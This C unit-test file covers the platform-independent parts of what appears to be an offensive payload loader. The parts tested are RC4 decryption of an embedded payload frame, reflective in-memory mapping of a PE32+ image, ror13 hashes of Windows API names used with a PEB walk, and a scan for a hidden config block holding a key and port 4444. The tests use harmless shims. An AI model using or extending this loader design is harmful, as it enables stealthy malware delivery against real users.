/*
 * test_stub.c — host test for the PURE parts of the Mode-3 loader (stub.c).
 *
 * This is NOT a Windows test. It compiles stub.c for the build host
 * (-DRD_HOST_TEST removes the PEB walk, the kernel32 wrapper and stub_entry) and
 * exercises the pieces that have no OS dependency:
 *
 *   1. rc4_apply        — against the RFC 6229 test vectors (so it is RC4, not
 *                         just *some* stream cipher), plus the self-inverse.
 *   2. payload_decode   — the pkg/loaderpack frame u32be(len) || ciphertext,
 *                         including the truncation refusal.
 *   3. exec_payload_impl — the whole PE32+ map: headers, one section, one DIR64
 *                         relocation and one name import, over a hand-built PE.
 *                         The callbacks are shims, so nothing executes.
 *   4. ror13 constants  — the RD_H_* precomputed hashes re-derived at runtime, so
 *                         a stale constant is a failure and not a silent
 *                         unresolvable import.
 *   5. find_config_in   — the acquisition scan on a plain buffer, including the
 *                         marker-needs-its-complement guard.
 *   6. acquisition      — the full [config][frame] round-trip cmd/stubpack
 *                         writes: find the config, decode with its own key.
 *
 * Run with:  ./build.sh test
 */
#include "../stub.h"

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static int failures = 0;

#define CHECK(cond, ...)                                                       \
    do {                                                                       \
        if (!(cond)) {                                                         \
            failures++;                                                        \
            printf("FAIL %s:%d: ", __FILE__, __LINE__);                        \
            printf(__VA_ARGS__);                                               \
            printf("\n");                                                      \
        }                                                                      \
    } while (0)

/* ---------------- 1. RC4 (RFC 6229) ---------------- */

static void test_rc4(void) {
    /* RFC 6229, key {0x01,0x02,0x03,0x04,0x05}: Offset 0, first 16 keystream
     * bytes. RC4 XOR 0x00 is the keystream. */
    const unsigned char key[5] = {0x01, 0x02, 0x03, 0x04, 0x05};
    const unsigned char want[16] = {
        0xb2, 0x39, 0x63, 0x05, 0xf0, 0x3d, 0xc0, 0x27,
        0xcc, 0xc3, 0x52, 0x4a, 0x0a, 0x11, 0x18, 0xa8,
    };
    u8 buf[16];
    memset(buf, 0, sizeof(buf));
    CHECK(rc4_apply(key, sizeof(key), buf, sizeof(buf)) == 0, "rc4 return != 0");
    CHECK(memcmp(buf, want, sizeof(want)) == 0, "RFC 6229 vector mismatch");

    /* Self-inverse: encrypt then encrypt again restores the plaintext. */
    u8 data[32];
    u8 orig[32];
    for (int i = 0; i < 32; i++) data[i] = (u8)(i * 7 + 1);
    memcpy(orig, data, sizeof(data));
    rc4_apply(key, sizeof(key), data, sizeof(data));
    CHECK(memcmp(data, orig, sizeof(data)) != 0, "RC4 changed nothing");
    rc4_apply(key, sizeof(key), data, sizeof(data));
    CHECK(memcmp(data, orig, sizeof(data)) == 0, "RC4 is not self-inverse");

    CHECK(rc4_apply(key, 0, data, sizeof(data)) != 0, "empty key accepted");
}

/* ---------------- 2. loaderpack frame ---------------- */

static void test_frame(void) {
    const u8 key[] = "VectorKey";
    u8 plain[10] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10};

    /* framed = u32be(len) || rc4(key, plain) */
    u8 framed[64];
    framed[0] = 0;
    framed[1] = 0;
    framed[2] = 0;
    framed[3] = (u8)sizeof(plain);
    memcpy(framed + 4, plain, sizeof(plain));
    CHECK(rc4_apply(key, (u32)(sizeof(key) - 1), framed + 4, sizeof(plain)) == 0,
          "encrypt failed");

    u8 *pe = NULL;
    u64 pe_len = 0;
    CHECK(payload_decode(framed, 4 + sizeof(plain), key, (u32)(sizeof(key) - 1),
                         &pe, &pe_len) == 0,
          "payload_decode failed");
    CHECK(pe_len == sizeof(plain), "decoded len = %llu",
          (unsigned long long)pe_len);
    CHECK(pe == framed + 4, "decoded pointer not in place");
    CHECK(memcmp(pe, plain, sizeof(plain)) == 0, "round-trip mismatch");

    /* Header larger than the buffer must be refused, not over-read. */
    u8 bad[8] = {0xff, 0xff, 0xff, 0xff, 1, 2, 3, 4};
    CHECK(payload_decode(bad, sizeof(bad), key, 9, &pe, &pe_len) != 0,
          "over-long header accepted");

    /* Too short for even a header. */
    CHECK(payload_decode(bad, 3, key, 9, &pe, &pe_len) != 0,
          "3-byte frame accepted");
}

/* ---------------- 3. PE32+ mapper ---------------- */

static int protect_calls;
static void *protect_base;
static u64 protect_size;
static u32 protect_newprot;

static void *shim_alloc(void *addr, u64 size, u32 type, u32 protect) {
    (void)addr; (void)type; (void)protect;
    return calloc(1, (size_t)size);
}
static int shim_protect(void *addr, u64 size, u32 newprot, u32 *old) {
    protect_calls++;
    protect_base = addr;
    protect_size = size;
    protect_newprot = newprot;
    if (old) *old = 0x04;
    return 1;
}
static void *shim_loadlib(const char *name) {
    return strcmp(name, "KERNEL32.dll") == 0 ? (void *)0xDEAD0000 : NULL;
}
static void *shim_getproc(void *mod, const char *name) {
    (void)mod;
    return strcmp(name, "ExitProcess") == 0 ? (void *)0xBEEF0000 : NULL;
}

static void put32(u8 *p, u32 v) { memcpy(p, &v, 4); }
static void put64(u8 *p, u64 v) { memcpy(p, &v, 8); }
static u64 get64(const u8 *p) { u64 v; memcpy(&v, p, 8); return v; }

/*
 * build_pe builds the smallest PE32+ that exercises every path in
 * exec_payload_impl: one .text section, one DIR64 relocation at RVA 0x1010 and
 * one import of KERNEL32.dll!ExitProcess via RVA 0x1040.
 */
static u8 *build_pe(u64 *out_len) {
    const u64 total = 0x400; /* 0x200 headers + 0x200 section */
    u8 *pe = (u8 *)calloc(1, (size_t)total);
    *out_len = total;

    /* DOS header: MZ, e_lfanew at 0x3C. */
    pe[0] = 'M';
    pe[1] = 'Z';
    put32(pe + 0x3C, 0x40);

    /* PE signature + IMAGE_FILE_HEADER at 0x44. */
    memcpy(pe + 0x40, "PE\0\0", 4);
    pe[0x44] = 0x64; /* Machine = 0x8664 (AMD64), LE */
    pe[0x45] = 0x86;
    pe[0x46] = 1;    /* NumberOfSections = 1 */
    pe[0x44 + 16] = 0xF0; /* SizeOfOptionalHeader = 240, LE */
    pe[0x44 + 17] = 0x00;

    const u64 oh = 0x58; /* optional header */
    pe[oh + 0] = 0x0B;   /* Magic = 0x20b (PE32+), LE */
    pe[oh + 1] = 0x02;
    put32(pe + oh + 16, 0x1000);         /* AddressOfEntryPoint */
    put64(pe + oh + 24, 0x140000000ULL); /* ImageBase */
    put32(pe + oh + 56, 0x2000);         /* SizeOfImage */
    put32(pe + oh + 60, 0x200);          /* SizeOfHeaders */
    put32(pe + oh + 108, 16);            /* NumberOfRvaAndSizes */
    /* DataDirectory[1] = import; [5] = base relocations. */
    put32(pe + oh + 112 + 1 * 8, 0x1080);
    put32(pe + oh + 112 + 1 * 8 + 4, 40);
    put32(pe + oh + 112 + 5 * 8, 0x10C0);
    put32(pe + oh + 112 + 5 * 8 + 4, 12);

    /* One section header at 0x148. */
    const u64 sh = 0x148;
    memcpy(pe + sh, ".text", 5);
    put32(pe + sh + 8, 0x200);   /* VirtualSize */
    put32(pe + sh + 12, 0x1000); /* VirtualAddress */
    put32(pe + sh + 16, 0x200);  /* SizeOfRawData */
    put32(pe + sh + 20, 0x200);  /* PointerToRawData */

    /* Section body lives at file offset 0x200 (VA 0x1000). */
    put64(pe + 0x200 + 0x10, 0x1234); /* relocation target, RVA 0x1010 */
    put64(pe + 0x200 + 0x20, 0x1000); /* IAT[0], RVA 0x1020 (overwritten) */
    put64(pe + 0x200 + 0x30, 0x1040); /* ILT[0], RVA 0x1030 */
    put64(pe + 0x200 + 0x38, 0);      /* ILT terminator */
    pe[0x200 + 0x40] = 0;             /* hint (u16) */
    pe[0x200 + 0x41] = 0;
    memcpy(pe + 0x200 + 0x42, "ExitProcess", 11 + 1); /* RVA 0x1042 */
    /* IMAGE_IMPORT_DESCRIPTOR at RVA 0x1080 (file 0x280). */
    put32(pe + 0x200 + 0x80, 0x1030);        /* OriginalFirstThunk */
    put32(pe + 0x200 + 0x80 + 12, 0x10A0);   /* Name */
    put32(pe + 0x200 + 0x80 + 16, 0x1020);   /* FirstThunk */
    memcpy(pe + 0x200 + 0xA0, "KERNEL32.dll", 13); /* RVA 0x10A0 */
    /* Base relocation block at RVA 0x10C0 (file 0x2C0). */
    put32(pe + 0x200 + 0xC0, 0x1000); /* PageRVA */
    put32(pe + 0x200 + 0xC4, 12);     /* BlockSize */
    pe[0x200 + 0xC8] = 0x10;          /* entry 0xA010: type 10, offset 0x010 */
    pe[0x200 + 0xC9] = 0xA0;
    return pe;
}

static void test_pe_map(void) {
    u64 len = 0;
    u8 *pe = build_pe(&len);

    u8 *entry = exec_payload_impl(pe, len, shim_alloc, shim_protect,
                                  shim_loadlib, shim_getproc);
    CHECK(entry != NULL, "PE32+ map returned NULL");
    if (entry) {
        u8 *base = entry - 0x1000;
        u64 delta = (u64)(uintptr_t)base - 0x140000000ULL;

        CHECK(get64(base + 0x1010) == 0x1234ULL + delta,
              "reloc: got %llx want %llx",
              (unsigned long long)get64(base + 0x1010),
              (unsigned long long)(0x1234ULL + delta));
        CHECK(get64(base + 0x1020) == (u64)(uintptr_t)0xBEEF0000,
              "IAT not patched: got %llx",
              (unsigned long long)get64(base + 0x1020));
        CHECK(protect_calls == 1, "protect called %d times", protect_calls);
        CHECK(protect_base == (void *)base && protect_size == 0x2000,
              "protect args wrong");
        CHECK(protect_newprot == 0x20, "protect not PAGE_EXECUTE_READ");
        free(base);
    }
    free(pe);
}

static void test_pe_refusals(void) {
    u8 junk[0x100];
    memset(junk, 0x90, sizeof(junk));
    CHECK(exec_payload_impl(junk, sizeof(junk), shim_alloc, shim_protect,
                            shim_loadlib, shim_getproc) == NULL,
          "non-MZ input accepted");

    u8 mz[0x100];
    memset(mz, 0, sizeof(mz));
    mz[0] = 'M';
    mz[1] = 'Z';
    CHECK(exec_payload_impl(mz, sizeof(mz), shim_alloc, shim_protect,
                            shim_loadlib, shim_getproc) == NULL,
          "truncated MZ accepted");
}

/* ---------------- 4. ror13 precomputed constants ---------------- */

/*
 * Re-derive every RD_H_* hash. The module name is the uppercase ASCII form the
 * PEB wide-name hash uppercases to, so "KERNEL32.DLL" is already the right input.
 */
static void test_hashes(void) {
    CHECK(ror13("KERNEL32.DLL") == RD_H_KERNEL32_DLL, "kernel32 hash stale");
    CHECK(ror13("VirtualAlloc") == RD_H_VIRTUALALLOC, "VirtualAlloc hash stale");
    CHECK(ror13("VirtualProtect") == RD_H_VIRTUALPROTECT, "VirtualProtect hash stale");
    CHECK(ror13("LoadLibraryA") == RD_H_LOADLIBRARYA, "LoadLibraryA hash stale");
    CHECK(ror13("GetProcAddress") == RD_H_GETPROCADDR, "GetProcAddress hash stale");
}

/* ---------------- 5. acquisition layout: find_config_in ---------------- */

/*
 * These exercise the bytes cmd/stubpack writes, on a plain heap buffer rather
 * than in the loader's own address space: [ pad ][ stub_config_t ][ frame ]. If
 * the Go writer and this reader disagree on the 608-byte offsets or the frame
 * position, this fails here rather than on a target.
 */
static void test_find_config_in(void) {
    const u64 cfg_off = 100; /* arbitrary non-zero offset into the blob */
    const u64 total = cfg_off + sizeof(stub_config_t) + 16;
    u8 *blob = (u8 *)calloc(1, (size_t)total);

    stub_config_t cfg;
    memset(&cfg, 0, sizeof(cfg));
    cfg.marker = RD_CFG_MARKER;
    cfg.marker_xor = RD_CFG_MARKER_XOR;
    cfg.port = 4444;
    cfg.rc4_key_len = 5;
    cfg.payload_len = 20; /* a 4-byte header + 16 ciphertext */
    memcpy(cfg.rc4_key, "abcde", 5);
    memcpy(blob + cfg_off, &cfg, sizeof(cfg));

    const stub_config_t *found = find_config_in(blob, total);
    CHECK(found == (const stub_config_t *)(void *)(blob + cfg_off),
          "find_config_in missed the config at offset %llu",
          (unsigned long long)cfg_off);
    if (found) {
        CHECK(found->port == 4444, "port mis-read");
        CHECK(found->rc4_key_len == 5, "rc4_key_len mis-read");
        CHECK(found->payload_len == 20, "payload_len mis-read");
        CHECK(memcmp(found->rc4_key, "abcde", 5) == 0, "rc4_key mis-read");
    }

    /* Buffer shorter than a config can never contain one. */
    CHECK(find_config_in(blob, sizeof(stub_config_t) - 1) == NULL,
          "config found in a too-short buffer");
    CHECK(find_config_in(NULL, total) == NULL, "NULL base accepted");

    /* The marker alone (no complement) must NOT match: this is the guard that
     * keeps the Windows wrapper from matching the movabs immediate in its own
     * code stream. */
    u8 *lone = (u8 *)calloc(1, (size_t)sizeof(stub_config_t));
    u64 m = RD_CFG_MARKER;
    memcpy(lone, &m, 8);
    CHECK(find_config_in(lone, sizeof(stub_config_t)) == NULL,
          "bare marker matched without its complement");
    free(lone);

    /* The complement must be at exactly offset 8 — 16 must not match. */
    memset(blob + cfg_off, 0, sizeof(stub_config_t));
    memcpy(blob + cfg_off, &m, 8);
    u64 mx = RD_CFG_MARKER_XOR;
    memcpy(blob + cfg_off + 16, &mx, 8);
    CHECK(find_config_in(blob, total) == NULL,
          "marker+complement 8 bytes apart accepted");

    free(blob);
}

/*
 * The full acquisition round-trip the way the loader runs it: locate the config,
 * take the frame from cfg + sizeof(stub_config_t), decode with the config's own
 * key, and get the original plaintext back. This is what cmd/stubpack produces
 * and what stub_entry consumes; only the Windows syscall layer is untested.
 */
static void test_acquisition_roundtrip(void) {
    static const u8 key[] = "VectorKey";
    u8 plain[16];
    for (int i = 0; i < 16; i++) plain[i] = (u8)(0x41 + i);

    const u64 cfg_off = 32;
    const u64 total = cfg_off + sizeof(stub_config_t) + 4 + sizeof(plain);
    u8 *blob = (u8 *)calloc(1, (size_t)total);

    stub_config_t cfg;
    memset(&cfg, 0, sizeof(cfg));
    cfg.marker = RD_CFG_MARKER;
    cfg.marker_xor = RD_CFG_MARKER_XOR;
    cfg.rc4_key_len = (u8)(sizeof(key) - 1);
    memcpy(cfg.rc4_key, key, sizeof(key) - 1);
    cfg.payload_len = 4 + sizeof(plain); /* FRAME length, header included */
    memcpy(blob + cfg_off, &cfg, sizeof(cfg));

    /* frame = u32be(len) || rc4(key, plain), immediately after the config. */
    u8 *frame = blob + cfg_off + sizeof(stub_config_t);
    frame[0] = 0;
    frame[1] = 0;
    frame[2] = 0;
    frame[3] = (u8)sizeof(plain);
    memcpy(frame + 4, plain, sizeof(plain));
    CHECK(rc4_apply(key, (u32)(sizeof(key) - 1), frame + 4, sizeof(plain)) == 0,
          "frame encrypt failed");

    const stub_config_t *found = find_config_in(blob, total);
    CHECK(found != NULL, "acquisition: config not found");
    if (found) {
        u8 *f = (u8 *)(void *)found + sizeof(stub_config_t);
        u8 *pe = NULL;
        u64 pe_len = 0;
        CHECK(payload_decode(f, found->payload_len, found->rc4_key,
                             found->rc4_key_len, &pe, &pe_len) == 0,
              "acquisition: payload_decode failed");
        CHECK(pe_len == sizeof(plain), "acquisition: decoded len wrong");
        CHECK(pe && memcmp(pe, plain, sizeof(plain)) == 0,
              "acquisition: round-trip mismatch");
    }
    free(blob);
}

int main(void) {
    test_rc4();
    test_frame();
    test_pe_map();
    test_pe_refusals();
    test_hashes();
    test_find_config_in();
    test_acquisition_roundtrip();

    if (failures == 0) {
        printf("PASS test_stub: rc4 (RFC 6229), loaderpack frame, PE32+ map, "
               "ror13 constants, config scan + acquisition round-trip\n");
        return 0;
    }
    printf("%d check(s) failed\n", failures);
    return 1;
}
